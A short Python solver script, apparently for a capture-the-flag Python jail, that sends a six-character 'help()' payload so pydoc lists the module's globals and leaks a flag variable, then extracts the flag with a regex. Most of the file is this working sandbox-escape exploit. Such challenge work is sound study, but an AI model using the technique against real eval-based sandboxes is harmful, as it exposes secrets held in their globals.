import re
import sys

# Payload (<= 6 ASCII chars for the jail):
#   "help()"  -> pydoc interactive help, reads further lines from stdin
#   "__main__" -> pydoc prints module DATA section, which lists ALPACA_FLAG
#   "quit"    -> leave help, eval returns, jail exits
PAYLOAD = b"help()\n__main__\nquit\n"


def main():
    sys.stdout.buffer.write(PAYLOAD)
    sys.stdout.buffer.flush()
    data = sys.stdin.buffer.read().decode("utf-8", "replace")
    for line in data.splitlines():
        if "ALPACA_FLAG" in line and "=" in line:
            m = re.search(r"ALPACA_FLAG\s*=\s*['\"](.*)['\"]\s*$", line.strip())
            if m:
                print(m.group(1), file=sys.stderr)
                return 0
    print("flag line not found; tail of response:", file=sys.stderr)
    print(data[-500:], file=sys.stderr)
    return 1


if __name__ == "__main__":
    sys.exit(main())
